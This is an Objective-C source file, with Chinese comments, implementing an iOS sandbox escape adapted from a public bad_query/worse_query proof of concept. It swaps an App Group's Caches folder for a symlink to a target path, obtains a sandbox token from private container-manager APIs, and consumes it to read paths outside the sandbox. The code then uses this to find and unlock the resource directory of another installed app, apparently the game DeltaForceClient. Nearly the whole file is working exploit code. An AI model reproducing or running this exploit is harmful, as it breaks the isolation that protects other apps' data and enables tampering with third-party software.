//
//  SandboxEscape.m  (v2)
//  基于 bad_query / worse_query 公开原理（forcequitOS PoC）
//  改进点：
//    1) 多库、多候选符号名，逐个 dlsym 并记录失败原因
//    2) App Group 从运行时 entitlements 读取（不再靠猜）
//    3) 申请扩展前会先确保中间目录已授权
//    4) 所有失败都返回可读的原因，方便实机排查
//

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <sandbox.h>

// sandbox_extension_consume 在部分 SDK 里没有导出，用 dlsym 取，避免符号缺失时崩溃
typedef int64_t (*fn_consume)(const char *);
typedef void    (*fn_release)(int64_t);
static fn_consume p_consume = NULL;
static fn_release p_release = NULL;
static void LoadSandboxExt(void) {
    if (p_consume) return;
    void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_LAZY);
    if (!h) h = RTLD_DEFAULT;
    p_consume = (fn_consume)dlsym(h, "sandbox_extension_consume");
    p_release = (fn_release)dlsym(h, "sandbox_extension_release");
}

#import <sys/stat.h>
#import <dirent.h>
#import <fcntl.h>
#import <unistd.h>
#import <Security/Security.h>

// SecTask 相关符号在部分 SDK 里没有头文件，这里手写声明并用 dlsym 取
typedef struct __SecTask *SecTaskRef;
typedef SecTaskRef (*fn_task_self)(CFAllocatorRef);
typedef CFTypeRef   (*fn_task_ent)(SecTaskRef, CFStringRef, CFErrorRef *);
typedef CFDictionaryRef (*fn_task_ents)(SecTaskRef, CFArrayRef, CFErrorRef *);

static fn_task_self  p_task_self = NULL;
static fn_task_ent   p_task_ent  = NULL;
static fn_task_ents  p_task_ents = NULL;
static void LoadSecTask(void) {
    if (p_task_self) return;
    void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
    if (!sec) sec = RTLD_DEFAULT;
    p_task_self = (fn_task_self)dlsym(sec, "SecTaskCreateFromSelf");
    p_task_ent  = (fn_task_ent)dlsym(sec, "SecTaskCopyValueForEntitlement");
    p_task_ents = (fn_task_ents)dlsym(sec, "SecTaskCopyValuesForEntitlements");
}
#import "SandboxEscape.h"

typedef void *CQ;
typedef void *CQR;

typedef CQ   (*fn_create)(void);
typedef void (*fn_set_class)(CQ, int);
typedef void (*fn_set_gid)(CQ, const char **);
typedef void (*fn_set_part)(CQ, int);
typedef CQR  (*fn_get_single)(CQ);
typedef char *(*fn_copy_token)(CQR);
typedef void (*fn_result_release)(CQR);
typedef void (*fn_query_free)(CQ);

static void *gLib = NULL;
static fn_create         p_create = NULL;
static fn_set_class      p_set_class = NULL;
static fn_set_gid        p_set_gid = NULL;
static fn_set_part       p_set_part = NULL;
static fn_get_single     p_get_single = NULL;
static fn_copy_token     p_copy_token = NULL;
static fn_result_release p_result_release = NULL;
static fn_query_free     p_query_free = NULL;

static const int CLASS_APP_GROUP     = 7;
static const int PART_LIBRARY_CACHES = 3;

static NSMutableArray<NSNumber *> *gHandles = nil;
static NSString *gLastError = nil;

NSString *SELastError(void) { return gLastError ?: @""; }

static void setErr(NSString **err, NSString *msg) {
    gLastError = msg;
    if (err) *err = msg;
}

BOOL SEInit(NSString **err) {
    if (p_create && p_copy_token) return YES;

    // 1) 依次尝试多个可能的库
    const char *libs[] = {
        "/usr/lib/system/libsystem_containermanager.dylib",
        "/System/Library/PrivateFrameworks/ContainerManagerCommon.framework/ContainerManagerCommon",
        "/usr/lib/libcontainer.dylib",
        "/usr/lib/system/libcontainer.dylib",
        NULL
    };
    // 把所有能打开的库都收进来，符号从每个库里都去找
    static void *handles[8];
    int nH = 0;
    for (int i = 0; libs[i] && nH < 7; i++) {
        void *h = dlopen(libs[i], RTLD_NOW | RTLD_GLOBAL);
        if (h) handles[nH++] = h;
    }
    handles[nH++] = RTLD_DEFAULT;   // 兜底：全局符号表
    if (nH <= 1) {
        setErr(err, @"候选库全加载失败");
        return NO;
    }
    gLib = handles[0];

    // 2) 每个符号尝试多组候选名
    struct { void **slot; const char *names[4]; } table[] = {
        { (void **)&p_create,         {"container_query_create", NULL} },
        { (void **)&p_set_class,      {"container_query_set_class", NULL} },
        { (void **)&p_set_gid,        {"container_query_set_group_identifiers", NULL} },
        { (void **)&p_set_part,       {"container_query_set_part", NULL} },
        { (void **)&p_get_single,     {"container_query_get_single_result", "container_query_get_result", NULL} },
        { (void **)&p_copy_token,     {"container_copy_sandbox_token", "container_query_result_copy_sandbox_token", NULL} },
        { (void **)&p_result_release, {"container_query_result_release", NULL} },
        { (void **)&p_query_free,     {"container_query_free", "container_query_release", NULL} },
    };
    NSMutableString *missing = [NSMutableString string];
    for (unsigned i = 0; i < sizeof(table)/sizeof(table[0]); i++) {
        for (int k = 0; k < 4 && table[i].names[k]; k++) {
            for (int hi = 0; hi < nH && !(*table[i].slot); hi++) {
                void *sym = dlsym(handles[hi], table[i].names[k]);
                if (sym) *table[i].slot = sym;
            }
            if (*table[i].slot) break;
        }
        if (*table[i].slot == NULL) {
            [missing appendFormat:@" %s", table[i].names[0]];
        }
    }

    // 必需符号
    if (!p_create || !p_set_class || !p_set_gid || !p_set_part || !p_get_single || !p_copy_token) {
        setErr(err, [NSString stringWithFormat:@"必需符号缺失:%@", missing]);
        return NO;
    }
    if (!gHandles) gHandles = [NSMutableArray array];
    return YES;
}

// 从运行时 entitlements 读真实的 App Group ID
static NSString *RealAppGroupID(NSString **err) {
    // ① 运行时 entitlements（最准）
    LoadSecTask();
    SecTaskRef task = p_task_self ? p_task_self(kCFAllocatorDefault) : NULL;
    if (task && p_task_ent) {
        CFTypeRef v = p_task_ent(
            task, CFSTR("com.apple.security.application-groups"), NULL);
        if (v) {
            if (CFGetTypeID(v) == CFArrayGetTypeID()) {
                CFArrayRef arr = (CFArrayRef)v;
                if (CFArrayGetCount(arr) > 0) {
                    CFStringRef s = CFArrayGetValueAtIndex(arr, 0);
                    if (CFGetTypeID(s) == CFStringGetTypeID()) {
                        NSString *gid = [NSString stringWithString:(__bridge NSString *)s];
                        CFRelease(v);
                        CFRelease(task);
                        return gid;
                    }
                }
            }
            CFRelease(v);
        }
        CFRelease(task);
    }
    // ② Info.plist 里我们自己写的 AppGroups
    NSArray *g = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppGroups"];
    if (g.count) return g.firstObject;
    // ③ 兜底拼接
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    if (bid) return [@"group." stringByAppendingString:bid];
    setErr(err, @"拿不到 App Group ID");
    return nil;
}

// 列出运行时所有 entitlements（诊断用）
NSString *SEDumpEntitlements(void) {
    @try {
        NSMutableString *out = [NSMutableString string];
        LoadSecTask();
        if (!p_task_self) return @"SecTaskCreateFromSelf 符号不可用";
        SecTaskRef task = p_task_self(kCFAllocatorDefault);
        if (!task) return @"SecTaskCreateFromSelf 返回 NULL";
        NSString *res = nil;
        if (p_task_ent) {
            CFTypeRef v = p_task_ent(task, CFSTR("com.apple.security.application-groups"), NULL);
            if (v) {
                res = [NSString stringWithFormat:@"application-groups = %@", (__bridge id)v];
                CFRelease(v);
            }
        }
        CFRelease(task);
        return res ?: @"读不到 application-groups（签名可能剥离了 entitlements）";
    } @catch (NSException *e) {
        return [NSString stringWithFormat:@"SEDumpEntitlements 异常: %@", e.reason];
    }
}

// 判断当前进程是否已经能直接访问某路径（越狱 + platform-application 时成立）
static BOOL CanAccessDirectly(NSString *path) {
    const char *p = [path fileSystemRepresentation];
    if (!p) return NO;
    // 目录就试 opendir，文件就试 open
    BOOL isDir = NO;
    [[NSFileManager defaultManager] fileExistsAtPath:path isDirectory:&isDir];
    if (isDir) {
        DIR *d = opendir(p);
        if (!d) return NO;
        closedir(d);
        return YES;
    }
    int fd = open(p, O_RDONLY);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

BOOL SEGrantPath(NSString *targetPath, NSString **err) {
    // 0) 直连优先：越狱机 / 带 no-sandbox entitlement 时根本不需要逃逸
    if (CanAccessDirectly(targetPath)) {
        return YES;
    }
    if (!SEInit(err)) return NO;

    NSString *gid = RealAppGroupID(err);
    if (!gid) return NO;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSURL *groupURL = nil;
    @try {
        groupURL = [fm containerURLForSecurityApplicationGroupIdentifier:gid];
    } @catch (NSException *e) {
        setErr(err, [@"containerURL 异常: " stringByAppendingString:e.reason ?: @""]);
        return NO;
    }
    if (!groupURL) {
        setErr(err, [NSString stringWithFormat:
                     @"App Group 容器不存在: %@\n（签名时没有启用 App Groups，或 group id 不匹配）", gid]);
        return NO;
    }

    NSString *groupPath = [groupURL path];
    NSString *caches = [groupPath stringByAppendingPathComponent:@"Library/Caches"];
    NSString *libDir = [groupPath stringByAppendingPathComponent:@"Library"];

    // 确保 Library 存在
    [fm createDirectoryAtPath:libDir withIntermediateDirectories:YES attributes:nil error:nil];

    // ① 删掉 Caches，换成指向目标的符号链接
    [fm removeItemAtPath:caches error:nil];
    NSError *e1 = nil;
    if (![fm createSymbolicLinkAtPath:caches withDestinationPath:targetPath error:&e1]) {
        setErr(err, [NSString stringWithFormat:@"建符号链接失败: %@", e1.localizedDescription]);
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
        return NO;
    }

    // ② 查询 + 拿令牌 + 消费
    BOOL ok = NO;
    CQ q = p_create();
    if (!q) {
        setErr(err, @"container_query_create 返回 NULL");
    } else {
        p_set_class(q, CLASS_APP_GROUP);
        const char *ids[] = { [gid UTF8String], NULL };
        p_set_gid(q, ids);
        p_set_part(q, PART_LIBRARY_CACHES);

        CQR r = p_get_single(q);
        if (!r) {
            setErr(err, @"查询无结果（容器管理器没跟随符号链接）");
        } else {
            char *token = p_copy_token(r);
            if (!token) {
                setErr(err, @"container_copy_sandbox_token 返回 NULL");
            } else {
                LoadSandboxExt();
                int64_t h = p_consume ? p_consume(token) : -999;
                free(token);
                if (h >= 0) {
                    [gHandles addObject:@(h)];
                    ok = YES;
                } else {
                    if (h == -999) {
                        setErr(err, @"sandbox_extension_consume 符号不存在（dlsym 失败）");
                    } else {
                        setErr(err, [NSString stringWithFormat:
                                     @"sandbox_extension_consume 失败 handle=%lld", (long long)h]);
                    }
                }
            }
            if (p_result_release) p_result_release(r);
        }
        if (p_query_free) p_query_free(q);
    }

    // ③ 恢复 Caches 目录
    [fm removeItemAtPath:caches error:nil];
    [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];

    return ok;
}

// 找 DeltaForceClient.app 及其 paks 目录（需要先对 Bundle 根目录申请扩展）
NSString *SEResolvePaksDir(NSString **err) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *bases = @[@"/private/var/containers/Bundle/Application",
                       @"/var/containers/Bundle/Application"];

    for (NSString *base in bases) {
        // 能直接读就跳过逃逸（越狱机走这条）
        NSArray *direct = [fm contentsOfDirectoryAtPath:base error:nil];
        if (direct) {
            for (NSString *d in direct) {
                NSString *app = [NSString stringWithFormat:@"%@/%@/DeltaForceClient.app", base, d];
                if ([fm fileExistsAtPath:app]) {
                    NSString *paks = [app stringByAppendingPathComponent:
                                      @"cookeddata/deltaforce/content/paks"];
                    if ([fm fileExistsAtPath:paks]) return paks;
                }
            }
        }
        // 读不到就申请扩展
        NSString *gerr = nil;
        if (!SEGrantPath(base, &gerr)) {
            setErr(err, [NSString stringWithFormat:@"对 %@ 申请扩展失败: %@", base, gerr]);
            continue;
        }
        NSArray *dirs = [fm contentsOfDirectoryAtPath:base error:nil];
        if (!dirs) {
            setErr(err, [NSString stringWithFormat:@"列出了 %@ 但读不到内容", base]);
            continue;
        }
        for (NSString *d in dirs) {
            NSString *app = [NSString stringWithFormat:@"%@/%@/DeltaForceClient.app", base, d];
            if ([fm fileExistsAtPath:app]) {
                NSString *paks = [app stringByAppendingPathComponent:
                                  @"cookeddata/deltaforce/content/paks"];
                if ([fm fileExistsAtPath:paks]) {
                    SEGrantPath(paks, NULL);   // 顺手把 paks 也授权了
                    return paks;
                }
                // 路径不对就模糊搜
                NSArray *sub = [fm subpathsAtPath:app];
                for (NSString *s in sub) {
                    if ([s hasSuffix:@"/paks"] || [s isEqualToString:@"paks"]) {
                        NSString *p = [app stringByAppendingPathComponent:s];
                        BOOL isDir = NO;
                        if ([fm fileExistsAtPath:p isDirectory:&isDir] && isDir) {
                            SEGrantPath(p, NULL);
                            return p;
                        }
                    }
                }
                setErr(err, @"找到了 App 但里面没有 paks 目录");
                return nil;
            }
        }
    }
    setErr(err, @"遍历 Bundle 目录没找到 DeltaForceClient.app");
    return nil;
}

NSArray<NSString *> *SEListDir(NSString *dir) {
    SEGrantPath(dir, NULL);
    return [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:nil];
}
